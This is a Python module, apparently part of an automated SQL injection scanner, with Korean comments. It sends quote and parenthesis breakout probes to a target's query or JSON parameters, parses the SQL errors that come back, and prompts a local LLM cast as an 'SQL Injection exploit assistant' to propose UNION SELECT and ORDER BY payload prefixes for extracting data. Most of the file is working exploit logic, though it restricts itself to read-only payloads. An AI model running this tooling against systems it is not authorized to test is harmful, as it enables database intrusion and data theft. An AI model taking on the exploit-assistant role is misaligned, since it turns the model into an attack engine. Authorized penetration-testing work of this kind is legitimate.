"""LLMPoCAdvisor — 결정론 UNION 빌더가 '컨텍스트 발견 실패'일 때 비표준 주입 컨텍스트를 제안.

증거 기반(핵심): 한 방 추측이 아니라, 먼저 **결정론 차등 프로브 배터리**(여러 닫기 후보를
실제 주입)로 각 응답(에러 제목/성공/길이)을 모아 LLM 에게 '눈'을 준다. 에러가 사라지는(OK)
닫기가 올바른 컨텍스트 탈출이다. LLM 은 그 증거로 탈출 스타일을 제안만 하고, 확정은 그대로
센티넬 오라클(a*b 곱)이 한다(0 FP). 제안 payload 는 실행 전 read-only 필터 통과 필수.

불변식: LLM 은 '스타일 제안'만. 틀린/가짜 스타일은 오라클이 기각 → 복구 실패일 뿐 FP 아님.
"""

from __future__ import annotations

import html
import json
import re
from typing import Any

import requests

from ..core.urls import set_query_param
from ..verify.poc_safety import is_read_only

# 닫기 후보(따옴표×괄호 깊이×주석). base_val 앞에 붙여 차등 프로브로 '어느 닫기가 에러를 없애나'.
_CLOSERS = ["", "'", "')", "'))", "'-- ", "')-- ", "'))-- ", '"', '")', ")", ")-- "]

_SYSTEM = (
    "너는 SQL Injection 익스플로잇 보조자다. 입력이 SQL 에 결합돼 SQLi 가 **이미 확정**됐으나,"
    " 표준 UNION 컨텍스트로 재구성에 실패했다. 아래 '차등 프로브 응답'을 보고 주입 탈출 '닫기'"
    " 후보를 **3~4개 다양하게** 제안하라.\n"
    "**너는 정답 하나를 맞출 필요 없다** — 시스템이 각 후보를 실제 실행해 UNION 이 실행되는 것만"
    " 센티넬로 골라낸다. 그러니 **정답이 후보 안에 들어가도록 폭넓게** 내라(precision 은 시스템이,"
    " recall 은 네가). 주의: 'OK(에러없음)' 는 모호하다 — 문자열 안에 묻힌 무해한 `)`·`\"` 도 OK 라"
    " OK 하나만 믿지 말고 아래 단서로 **여러 컨텍스트를 동시에** 후보화하라:\n"
    "1) 따옴표: 어떤 따옴표(`'`/`\"`)가 구문 에러를 내나 → 문자열 구분자 후보. 단, 숫자 컨텍스트에서도"
    " `'` 는 에러날 수 있으니 **따옴표형과 숫자형을 둘 다** 후보에 넣어라.\n"
    "2) 괄호 깊이: 에러 꼬리(`near \"'%'\"`→`\"')%'\"`→`\"'))%'\"`)가 자라거나 OK 로 바뀌는 지점을"
    " 참고해 괄호 0~2개를 다르게 섞어라.\n"
    "대표 후보군(이 중 유망한 3~4개): `'` , `'))` , `)` , `))`.\n"
    "각 스타일 3필드: union_pre=\"<리드><닫기> UNION SELECT \", order_pre=\"1<닫기> ORDER BY \","
    " suf=\"-- \" (리드는 따옴표형이면 x, 숫자형이면 0).\n"
    "반드시 JSON 하나만:\n"
    '{"styles":[{"ctx":"string","union_pre":"x\' UNION SELECT ","order_pre":"1\' ORDER BY ","suf":"-- "},'
    '{"ctx":"string-paren2","union_pre":"x\')) UNION SELECT ","order_pre":"1\')) ORDER BY ","suf":"-- "},'
    '{"ctx":"numeric-paren","union_pre":"0) UNION SELECT ","order_pre":"1) ORDER BY ","suf":"-- "}]}\n'
    "- **읽기전용 SELECT/UNION 만.** INSERT/UPDATE/DELETE/DROP/; 등 쓰기·스택쿼리 금지.\n"
    "- JSON 객체 하나만, 그 외 텍스트 금지. 설명 금지."
)


class LLMPoCAdvisor:
    def __init__(self, client: Any = None, model: str = "qwen2.5:7b",
                 verbose: bool = False, timeout: float = 8.0) -> None:
        if client is None:
            from ..llm.client import OllamaClient
            client = OllamaClient(model=model)
        self.client = client
        self.verbose = verbose
        self.timeout = timeout

    def available(self) -> bool:
        try:
            return self.client.is_available()
        except Exception:  # noqa: BLE001
            return False

    # --- 결정론 차등 프로브(LLM 의 '눈') ------------------------------------
    def _probe_battery(self, target: Any, base_val: str, cookies: dict) -> str:
        rows: list[str] = []
        for c in _CLOSERS:
            probe = f"{base_val}{c}"
            ok, _why = is_read_only(probe)
            if not ok:                     # 안전필터(방어적) — 닫기 후보는 보통 읽기전용
                continue
            try:
                if target.kind == "json_body":
                    body = dict(target.body_template or {})
                    body[target.param] = probe
                    r = requests.request((target.method or "POST").upper(), target.url,
                                         json=body, cookies=cookies, timeout=self.timeout)
                else:
                    r = requests.get(set_query_param(target.url, target.param, probe),
                                     cookies=cookies, timeout=self.timeout)
                text = r.text or ""
            except Exception:  # noqa: BLE001
                rows.append(f"  q={probe!r} -> (요청 실패)")
                continue
            m = (re.search(r"Error:\s*([^<\n]+)", text)
                 or re.search(r"(SQLITE_ERROR|SQL error|syntax error|ORA-\d+|"
                              r"you have an error in your sql)[^<\n]*", text, re.I))
            if m:
                rows.append(f"  q={probe!r} -> ERROR: {html.unescape(m.group(0)).strip()[:100]}")
            else:
                rows.append(f"  q={probe!r} -> OK(에러없음), len={len(text)}")
        return "차등 프로브 응답(닫기 후보별):\n" + "\n".join(rows)

    def propose_styles(self, target: Any, cookies: dict | None = None,
                       base_val: str = "1", max_styles: int = 4, retries: int = 2) -> list:
        """차등 프로브로 증거를 모아 LLM 에게 탈출 스타일을 제안받는다(flaky 흡수 위해 재시도).

        반환: (ctx, union_pre, order_pre, suf) 튜플 목록. 확정은 호출측 오라클이 한다.
        """
        if not self.available():
            return []
        cookies = cookies or {}
        evidence = self._probe_battery(target, base_val, cookies)
        if self.verbose:
            print("[PoC자문] " + evidence)
        for _ in range(max(1, retries + 1)):
            styles = self._ask(base_val, evidence, max_styles)
            if styles:
                if self.verbose:
                    print(f"[PoC자문] 스타일 후보 {len(styles)}개: {[s[0] for s in styles]}")
                return styles
        if self.verbose:
            print("[PoC자문] 스타일 제안 실패(재시도 소진)")
        return []

    def _ask(self, base_val: str, evidence: str, max_styles: int) -> list:
        user = (f"원래 입력값: {base_val!r}\n{evidence}\n"
                "이 컨텍스트를 탈출하는 UNION 스타일을 JSON 으로 제안하라.")
        try:
            result = self.client.chat(
                [{"role": "system", "content": _SYSTEM},
                 {"role": "user", "content": user}])
        except Exception:  # noqa: BLE001
            return []
        data = _parse_json(getattr(result, "content", "") or "")
        if not isinstance(data, dict):
            return []
        out: list = []
        for s in (data.get("styles") or [])[:max_styles]:
            if not isinstance(s, dict):
                continue
            up, op, sf = s.get("union_pre"), s.get("order_pre"), s.get("suf")
            if not (isinstance(up, str) and isinstance(op, str) and isinstance(sf, str)):
                continue
            if "union select" not in up.lower():   # UNION 접두 형식 방어
                continue
            ctx = str(s.get("ctx") or "").strip().strip(".").strip() or "llm-derived"
            out.append((ctx[:40], up, op, sf))
        return out


def _parse_json(text: str) -> dict | None:
    if not text:
        return None
    m = re.search(r"\{.*\}", text, re.DOTALL)   # greedy: 첫 { ~ 마지막 } (끝 잡음 무시)
    if not m:
        return None
    try:
        obj = json.loads(m.group(0))
        return obj if isinstance(obj, dict) else None
    except json.JSONDecodeError:
        return None
